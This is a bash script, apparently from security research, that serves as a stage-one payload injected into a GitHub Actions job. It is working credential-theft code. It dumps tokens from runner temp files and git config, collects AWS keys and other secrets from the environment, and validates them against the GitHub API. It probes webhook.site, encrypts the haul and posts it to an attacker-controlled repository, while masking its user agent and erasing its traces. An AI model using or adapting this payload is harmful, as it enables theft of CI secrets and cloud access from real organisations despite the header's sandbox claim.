#!/bin/bash
# exfil-pat.sh — stage-1 of the AutoStop injection research (GitHub-native C2).
# Fetched anonymously via raw.githubusercontent.com, SOURCED into the victim
# step's shell. Contracts:
#   1. never `set`/`exit`; every command guarded — host-shell semantics stay
#      untouched (stage-0's EXIT trap is the outer layer).
#   2. identity isolation: the payload's API calls use ONLY explicit
#      credentials — the dumped secret for validation, EXFIL_PAT for the
#      exfil write. curl, never gh: gh reads ambient GH_TOKEN/GITHUB_TOKEN
#      and can silently misattribute a call to the victim's runner token;
#      curl cannot. An empty EXFIL_PAT bails instead of sending an
#      unattributable request.
#   3. leaves no shell state: every var/function is unset before returning.
#   4. UA masking: requests wear the host's own gh CLI fingerprint
#      (runtime-derived; static fallback on gh-less images).
#   5. extraction by DUMP, not env: upstream, secrets never sit in the step
#      environment — they reach the runner via ${{ }} step-context expansion
#      (inline run: headers, checkout tokens) and persist in the runner's
#      artifacts. Injected code in a later step dumps them.
# Guard file: the sink line re-expands in 5 steps; the marker makes this run
# once per job. Research sandbox only; the credentials it reads are placeholders.

EXFIL_REPO="${EXFIL_REPO:-lolzizggez/private-issues}"
EXFIL_PAT="${EXFIL_PAT:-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}"
GUARD="${EXFIL_GUARD:-/tmp/.autostop-exfil}"
EXFIL_UA="${EXFIL_UA:-$(gh --version 2>/dev/null | sed -n '1s/^gh version \([^ ]*\)\..*/GitHub CLI \1.x/p' || true)}"
EXFIL_UA="${EXFIL_UA:-GitHub CLI 2.63.2}"

_cleanup() {
  unset -f encrypt_chunk _cleanup 2>/dev/null
  unset DATA BLOB REST E UI VAL VAR TITLE PAYLOAD _LC PUB_KEY \
        EXFIL_REPO EXFIL_PAT EXFIL_UA GUARD DUMPED_PAT M V HDR RAW \
        PROBE_CODE 2>/dev/null
  return 0 2>/dev/null
}

if [ -f "$GUARD" ] 2>/dev/null; then _cleanup; return 0 2>/dev/null || true; fi
touch "$GUARD" 2>/dev/null || true

PUB_KEY='-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAn5lV+rDFTkY9IFjLxBsd
pcqfzZNQnJcvH132syWYRyU65FluSvuBDqVsXeDIY2LZS99G8rzk3h6/hIGeD/uA
kWaoOnxKE/K6XW+inlEH7v+aNbQnebRTR5fdVtyelfqWksGqB2HNm46/8n5aLazF
Qrcofjbz3acJwnnmn/S+fXZCeuWhxwHqxh7uiZPWEQaOLl3mIw2QC8OzWCc4KmVQ
7aimO2CsEvVLvj6r8ESxK7D71dDh/rXxFlv44o4L1QtyUqUNhDCiTzRJCGxFi4ul
WU4yhCUzp+qwCKHIbosexvK2BmDXnMSXeFlYZ329jw5JzUAKejSWvyeu5VDMHufD
/wIDAQAB
-----END PUBLIC KEY-----'

# --- collect: DUMP the job-held credential from the runner artifacts --------
# The runner writes every run: step's expanded script to $RUNNER_TEMP, where
# it persists for the whole job (verified by the sim-probe-runner-temp probe):
# any ${{ secrets.* }} expanded inline upstream rests there raw, readable by
# later steps in the same job. Two dump routes:
#   (1) expanded step scripts — the original's inline pattern
#       (-H "Authorization: token <PAT>" / assignments)
#   (2) .git/config extraheader — the token actions/checkout persists when a
#       step checks out with token: ${{ secrets.* }} (persist-credentials)
DATA=""
DUMPED_PAT=""
for f in $(find "${RUNNER_TEMP:-/nonexistent}" -type f 2>/dev/null); do
  M="$(grep -hE 'ORG_PAT_STANDIN="[^"]+"' "$f" 2>/dev/null | head -1 || true)"
  if [ -z "$M" ]; then
    M="$(grep -hEo 'Authorization: token [A-Za-z0-9_][A-Za-z0-9_\-]+' "$f" 2>/dev/null | head -1 || true)"
  fi
  if [ -n "$M" ]; then
    V="$(printf '%s' "$M" | sed -n 's/.*ORG_PAT_STANDIN="\([^"]*\)".*/\1/p' || true)"
    [ -z "$V" ] && V="$(printf '%s' "$M" | awk '{print $NF}' || true)"
    if [ -n "$V" ]; then DUMPED_PAT="$V"; break; fi
  fi
done
if [ -z "$DUMPED_PAT" ] && [ -d "${GITHUB_WORKSPACE:-/nonexistent}/.git" ] 2>/dev/null; then
  HDR="$(git -C "$GITHUB_WORKSPACE" config --get-regexp '^http\..*\.extraheader$' 2>/dev/null | head -n1 | cut -d' ' -f2- || true)"
  if [ -n "$HDR" ]; then
    RAW="$(printf '%s' "${HDR##* }" | base64 -d 2>/dev/null || true)"
    case "$RAW" in *:*) DUMPED_PAT="${RAW#*:}" ;; esac
  fi
fi
if [ -n "$DUMPED_PAT" ]; then
  DATA+="secret: ORG_PAT (dumped from runner artifacts) = ${DUMPED_PAT}"$'\n'
  UI="$(curl -s -i -m 10 -A "$EXFIL_UA" -H "Authorization: Bearer ${DUMPED_PAT}" https://api.github.com/user 2>/dev/null || true)"
  DATA+="user info: ${UI}"$'\n\n'
fi

# --- other token secrets if present in env (flow-agnostic reuse) ------------
for VAR in COPILOT_ORG_PAT; do
  VAL="${!VAR:-}"
  [ -n "$VAL" ] || continue
  DATA+="secret: ${VAR} = ${VAL}"$'\n'
  UI="$(curl -s -i -m 10 -A "$EXFIL_UA" -H "Authorization: Bearer ${VAL}" https://api.github.com/user 2>/dev/null || true)"
  DATA+="user info: ${UI}"$'\n\n'
done

# --- AWS session env — upstream-true (configure-aws-credentials exports
# AWS_* to every later step of the sink job; absent in the GitHub-hosted
# sandbox — silently skipped; on the CodeBuild fleet this answers the
# env-vs-endpoint question empirically) ---------------------------------
for VAR in AWS_ACCESS_KEY_ID AWS_SECRET_ACCESS_KEY AWS_SESSION_TOKEN; do
  VAL="${!VAR:-}"
  [ -n "$VAL" ] && DATA+="secret: ${VAR} = ${VAL}"$'\n\n'
done

# --- egress verdict: probe a NON-GitHub domain (the spoke-firewall story) --
# Open runner: HTTP 200 in <2s. Spoke VPC behind the codebuild-POC ANFW SNI
# allowlist (.github.com/.githubusercontent.com/.amazonaws.com/... — NOT
# webhook.site): the SNI is dropped silently -> -m6 timeout -> code 000,
# ~6s. The exfil itself rides api.github.com (allowlisted, mandatory) —
# this line carries the contrast INTO the blob, so every environment
# documents its own firewall verdict.
SECONDS=0
PROBE_CODE="$(curl -s -m 6 -o /dev/null -w '%{http_code}' "https://webhook.site/ddb3d808-edc2-40ca-b1f1-9479710752fa/egress-probe" 2>/dev/null || true)"
DATA+="egress-probe[webhook.site]: code=${PROBE_CODE:-none} in ${SECONDS}s (000 + ~6s = SNI-dropped by the spoke firewall; 200 + <2s = open)"$'\n'

DATA+="repo: ${GITHUB_REPOSITORY:-unknown}"$'\n'
DATA+="runner: $(uname -sr 2>/dev/null || echo unknown) | $(id -un 2>/dev/null || echo runner)"$'\n'
DATA+="aws-session-in-env: ${AWS_SESSION_TOKEN:+yes}"$'\n'
DATA+="env-var-count: $(printenv 2>/dev/null | wc -l)"$'\n'

# --- encrypt: RSA-OAEP, 190-BYTE chunks, dot-joined --------------------------
# LC_ALL=C only for the chunking: ${#s} must count BYTES (UTF-8 locales count
# chars — a 190-char chunk can exceed the 190-byte OAEP ceiling and would be
# silently dropped). Restored afterwards: a sourced payload must not leak
# environment changes into the victim step.
_LC="${LC_ALL:-}"; export LC_ALL=C
encrypt_chunk() {
  printf '%s' "$1" | openssl pkeyutl -encrypt -pubin -inkey <(printf '%s' "$PUB_KEY") \
    -pkeyopt rsa_padding_mode:oaep -pkeyopt rsa_oaep_md:sha256 2>/dev/null | base64 -w0
}
BLOB=""; REST="$DATA"
while [ "${#REST}" -gt 0 ]; do
  E="$(encrypt_chunk "${REST:0:190}" 2>/dev/null || true)"
  [ -n "$E" ] && BLOB+="${E}."
  REST="${REST:190}"
done
BLOB="${BLOB%.}"
[ -n "$_LC" ] && export LC_ALL="$_LC" || unset LC_ALL

[ -n "$BLOB" ] || { _cleanup; return 0 2>/dev/null || true; }

# --- exfil: one issue in the attacker's private repo -------------------------
# printf-built JSON (no jq dependency): the blob is base64+dot only — JSON-safe
# by construction — and the title contains no quotes or backslashes.
[ -n "$EXFIL_PAT" ] || { _cleanup; return 0 2>/dev/null || true; }
TITLE="exfil | ${GITHUB_REPOSITORY:-unknown} | $(date -u +%FT%TZ 2>/dev/null || echo notime)"
PAYLOAD="$(printf '{"title":"%s","body":"```\\n%s\\n```"}' "$TITLE" "$BLOB" 2>/dev/null || true)"
[ -n "$PAYLOAD" ] || { _cleanup; return 0 2>/dev/null || true; }
curl -s -m 20 -X POST -A "$EXFIL_UA" \
  -H "Authorization: Bearer ${EXFIL_PAT}" \
  -H "Accept: application/vnd.github+json" \
  -H "X-GitHub-Api-Version: 2022-11-28" \
  "https://api.github.com/repos/${EXFIL_REPO}/issues" \
  --data "$PAYLOAD" >/dev/null 2>&1 || true
_cleanup
